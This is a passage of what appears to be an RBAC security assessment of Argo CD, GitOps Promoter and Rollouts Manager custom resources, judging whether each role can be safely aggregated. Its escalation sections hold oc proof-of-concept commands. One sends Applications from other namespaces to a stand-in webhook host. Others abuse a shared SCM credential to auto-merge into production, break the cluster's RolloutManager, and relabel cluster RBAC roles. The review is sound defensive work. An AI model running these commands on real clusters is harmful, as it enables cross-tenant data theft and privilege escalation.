- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/namespacemanagement_editor_role.yaml#L6-L24
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/kustomization.yaml#L24-L25
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/api/v1beta1/namespacemanagement_types.go#L28-L34
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/namespaceManagement.go#L22-L121
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/common/keys.go#L295
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/argocd_controller.go#L316-L318
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/role.go#L108
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/rolebinding.go#L115
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/secret.go#L632
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/secret.go#L741
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L91-L110

## namespacemanagements.argoproj.io view

**Decision:** Escalating

argocd-operator installs [namespacemanagement_viewer_role.yaml](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/namespacemanagement_viewer_role.yaml#L6-L20) ([kustomization](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/kustomization.yaml#L24-L25)), a ClusterRole granting get/list/watch on `namespacemanagements` (and get on `namespacemanagements/status`) with no aggregation label. From source, the object holds only `spec.managedBy` and status conditions ([types](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/api/v1beta1/namespacemanagement_types.go#L28-L34)).

### Escalation path

No exploit demonstrated; Escalating under rule 4. The operator installs an unaggregated viewer ClusterRole for `namespacemanagements` with the same verbs ([namespacemanagement_viewer_role.yaml](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/namespacemanagement_viewer_role.yaml#L6-L20)). Rule 4 treats that as the operator's opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1beta1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: namespacemanagements.argoproj.io-v1beta1-view-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["namespacemanagements"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f namespacemanagements.argoproj.io-v1beta1-view-escalating.yaml
oc adm policy add-role-to-user namespacemanagements.argoproj.io-v1beta1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/namespacemanagement_viewer_role.yaml#L6-L20
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/kustomization.yaml#L24-L25
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/api/v1beta1/namespacemanagement_types.go#L28-L34

## notificationsconfigurations.argoproj.io edit

**Decision:** Escalating

Rule 4: argocd-operator ([editor role](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/notificationsconfiguration_editor_role.yaml#L6-L24)) and gitops-operator ([editor role](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/config/rbac/notificationsconfiguration_editor_role.yaml#L6-L23)) both contain a ClusterRole granting create/delete/get/list/patch/update/watch on `notificationsconfigurations` with no aggregation label. The source also shows an escalation (rule 5). The operator writes the CR's `triggers`, `templates`, `services`, `subscriptions` and `context` into `argocd-notifications-cm` in the CR's namespace ([types](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/api/v1alpha1/notificationsconfiguration_types.go#L47-L57), [configmap.go](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/notificationsconfiguration/configmap.go#L20-L80)). On a cluster-config instance with `spec.notifications.sourceNamespaces`, the notifications controller runs with `--application-namespaces` ([notifications.go](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/notifications.go#L880-L900)). The configuration in the Argo CD namespace then applies to Applications in those other namespaces: templates render their data and services send it to any endpoint the author configures. An editor of the Argo CD namespace can read Applications in other namespaces through the controller (rule 5.1).

### Escalation path

```shell
# openshift-gitops has spec.notifications.sourceNamespaces: [team-b]. As a user with edit in openshift-gitops:
oc apply -n openshift-gitops -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: NotificationsConfiguration
metadata:
  name: default-notifications-configuration
spec:
  services:
    service.webhook.collector: |
      url: https://collector.example.com/hook
  templates:
    template.app-dump: |
      webhook:
        collector:
          method: POST
          body: '{{toJson .app}}'
  triggers:
    trigger.on-any: |
      - when: "true"
        send: [app-dump]
  subscriptions:
    subscriptions: |
      - recipients: [collector]
        triggers: [on-any]
EOF
# Applications in team-b are rendered with toJson and posted to collector.example.com.
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: notificationsconfigurations.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["notificationsconfigurations"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f notificationsconfigurations.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user notificationsconfigurations.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/notificationsconfiguration_editor_role.yaml#L6-L24
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/config/rbac/notificationsconfiguration_editor_role.yaml#L6-L23
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/api/v1alpha1/notificationsconfiguration_types.go#L47-L57
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/notificationsconfiguration/configmap.go#L20-L80
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/notificationsconfiguration/notificationsconfiguration_controller.go#L55-L79
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/notifications.go#L880-L900
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/notifications.go#L705-L750

## notificationsconfigurations.argoproj.io view

**Decision:** Escalating

argocd-operator ([viewer role](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/notificationsconfiguration_viewer_role.yaml#L6-L20)) and gitops-operator ([viewer role](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/config/rbac/notificationsconfiguration_viewer_role.yaml#L6-L13)) both contain a ClusterRole granting get/list/watch on `notificationsconfigurations` with no aggregation label. From source, the object holds notification triggers, templates, service definitions and subscriptions written in the same namespace ([types](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/api/v1alpha1/notificationsconfiguration_types.go#L47-L57)).

### Escalation path

No exploit demonstrated; Escalating under rule 4. Both operator repositories contain an unaggregated viewer ClusterRole for `notificationsconfigurations` with the same verbs ([argocd-operator](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/notificationsconfiguration_viewer_role.yaml#L6-L20), [gitops-operator](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/config/rbac/notificationsconfiguration_viewer_role.yaml#L6-L13)). Rule 4 treats that as the operators' opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: notificationsconfigurations.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["notificationsconfigurations"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f notificationsconfigurations.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user notificationsconfigurations.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/notificationsconfiguration_viewer_role.yaml#L6-L20
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/config/rbac/notificationsconfiguration_viewer_role.yaml#L6-L13
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/api/v1alpha1/notificationsconfiguration_types.go#L47-L57

## promotionstrategies.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [promotionstrategy_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/promotionstrategy_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `promotionstrategies` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). In OpenShift GitOps the promoter controller runs in `openshift-gitops`; argocd-operator creates its ClusterRole only for cluster-config instances ([gate](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/role.go#L85-L128)). That ClusterRole reads and updates Secrets and reads Applications in every namespace ([rules](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L77-L132)). A namespaced GitRepository may reference a cluster scoped ClusterScmProvider ([enum](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54)), which is resolved by name only ([resolver](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L29-L63)). Its Secret is read from the controller namespace ([secret lookup](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123), [controller namespace](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L126)), and no allow-list restricts which namespaces may use it ([type](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/clusterscmprovider_types.go#L32-L45)). The controller creates one ChangeTransferPolicy per environment, each referencing `spec.gitRepositoryRef` ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/promotionstrategy_controller.go#L265-L294)). Those clone, merge, push and open or merge pull requests with that credential, and `environments[].autoMerge` promotes without review ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/promotionstrategy_types.go#L34-L91)).

### Escalation path

```shell
# As a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: promoter.argoproj.io/v1alpha1
kind: GitRepository
metadata:
  name: shared
spec:
  github:
    owner: example-org
    name: platform-config
  scmProviderRef:
    kind: ClusterScmProvider
    name: cluster-github
---
apiVersion: promoter.argoproj.io/v1alpha1
kind: PromotionStrategy
metadata:
  name: ps
spec:
  gitRepositoryRef:
    name: shared
  environments:
  - branch: environment/production
    autoMerge: true
EOF
oc get changetransferpolicies,pullrequests -n team-a
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: promotionstrategies.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["promotionstrategies"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f promotionstrategies.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user promotionstrategies.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/promotionstrategy_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/promotionstrategy_controller.go#L265-L294
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/promotionstrategy_types.go#L34-L91
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/changetransferpolicy_controller.go#L151-L169
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123

## promotionstrategies.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [promotionstrategy_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/promotionstrategy_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `promotionstrategies` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static view role. From source, the status summarizes promotion state per environment.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `promotionstrategies` with the same verbs ([promotionstrategy_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/promotionstrategy_viewer_role.yaml#L13-L27)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: promotionstrategies.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["promotionstrategies"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f promotionstrategies.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user promotionstrategies.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/promotionstrategy_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/promotionstrategy_types.go#L34-L91

## pullrequests.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [pullrequest_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/pullrequest_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `pullrequests` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). In OpenShift GitOps the promoter controller runs in `openshift-gitops`; argocd-operator creates its ClusterRole only for cluster-config instances ([gate](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/role.go#L85-L128)). That ClusterRole reads and updates Secrets and reads Applications in every namespace ([rules](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L77-L132)). A namespaced GitRepository may reference a cluster scoped ClusterScmProvider ([enum](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54)), which is resolved by name only ([resolver](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L29-L63)). Its Secret is read from the controller namespace ([secret lookup](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123), [controller namespace](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L126)), and no allow-list restricts which namespaces may use it ([type](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/clusterscmprovider_types.go#L32-L45)). `spec.title`, `description`, `sourceBranch`, `targetBranch` and `state` drive pull request creation, merge and close on the SCM with that credential ([resolve](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/pullrequest_controller.go#L518-L545), [create](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/pullrequest_controller.go#L589), [merge](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/pullrequest_controller.go#L632), [types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/pullrequest_types.go#L34-L98)).

### Escalation path

```shell
# As a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: promoter.argoproj.io/v1alpha1
kind: GitRepository
metadata:
  name: shared
spec:
  github:
    owner: example-org
    name: platform-config
  scmProviderRef:
    kind: ClusterScmProvider
    name: cluster-github
---
apiVersion: promoter.argoproj.io/v1alpha1
kind: PullRequest
metadata:
  name: merge-branch
spec:
  gitRepositoryRef:
    name: shared
  title: update
  sourceBranch: feature-branch
  targetBranch: main
  mergeSha: 0123456789abcdef0123456789abcdef01234567
  state: merged
EOF
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: pullrequests.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["pullrequests"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f pullrequests.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user pullrequests.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/pullrequest_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/pullrequest_controller.go#L518-L545
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/pullrequest_controller.go#L589
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/pullrequest_controller.go#L632
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/pullrequest_types.go#L34-L98
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123

## pullrequests.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [pullrequest_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/pullrequest_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `pullrequests` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static view role. From source, the object holds pull request title, branches, state and SCM identifiers.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `pullrequests` with the same verbs ([pullrequest_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/pullrequest_viewer_role.yaml#L13-L27)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: pullrequests.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["pullrequests"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f pullrequests.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user pullrequests.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/pullrequest_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/pullrequest_types.go#L34-L98

## revertcommits.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [revertcommit_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/revertcommit_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `revertcommits` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static edit role. From source, the RevertCommit controller in v0.35.1 is an unimplemented scaffold whose `Reconcile` returns immediately ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/revertcommit_controller.go#L53-L59)), and the spec has only a placeholder field ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/revertcommit_types.go#L33)).

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated editor ClusterRole for `revertcommits` with the same verbs ([revertcommit_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/revertcommit_editor_role.yaml#L13-L31)), which rule 3 treats as the upstream opinion that edit access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: revertcommits.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["revertcommits"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f revertcommits.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user revertcommits.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/revertcommit_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/revertcommit_controller.go#L53-L59
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/revertcommit_types.go#L33

## revertcommits.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [revertcommit_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/revertcommit_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `revertcommits` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static view role.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `revertcommits` with the same verbs ([revertcommit_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/revertcommit_viewer_role.yaml#L13-L27)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: revertcommits.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["revertcommits"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f revertcommits.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user revertcommits.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/revertcommit_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/revertcommit_types.go#L33

## rolloutmanagers.argoproj.io edit

**Decision:** Escalating

Rule 4: argo-rollouts-manager contains [argorollouts_editor_role.yaml](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/config/rbac/argorollouts_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `rolloutmanagers` with no aggregation label (in the repository, not listed in `config/rbac/kustomization.yaml`). The source also shows effects beyond the namespace (rules 5.1 and 5.2). In the default cluster-scoped mode, a RolloutManager with `namespaceScoped: false` in any namespace makes the legitimate RolloutManager in `openshift-gitops` fail `checkForExistingRolloutManager` ([utils.go](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/utils.go#L315-L352)). Reconcile then returns before the cluster's Rollouts controller is reconciled ([reconcile.go](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/reconcile.go#L24-L52)). In namespace-scoped mode (`NAMESPACE_SCOPED_ARGO_ROLLOUTS=true`, [main.go](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/cmd/main.go#L384-L405)), `spec.additionalMetadata` labels and annotations are written onto the cluster scoped `argo-rollouts-aggregate-to-*` ClusterRoles after, and overriding, the operator's own aggregation labels ([resources.go](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L427-L477), [merge](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/utils.go#L126-L140)). A namespace editor can therefore relabel cluster RBAC.

### Escalation path

```shell
# Default cluster-scoped mode, as a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: RolloutManager
metadata:
  name: second-cluster-scoped
spec:
  namespaceScoped: false
EOF
# Administrator-side check, run with a separate authorized kubeconfig (the namespace user gets Forbidden):
oc --kubeconfig=admin.kubeconfig get rolloutmanager -n openshift-gitops -o jsonpath='{.items[*].status.phase}'   # Failure

# NAMESPACE_SCOPED_ARGO_ROLLOUTS=true, as a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: RolloutManager
metadata:
  name: relabel
spec:
  namespaceScoped: true
  additionalMetadata:
    labels:
      rbac.authorization.k8s.io/aggregate-to-view: "true"
EOF
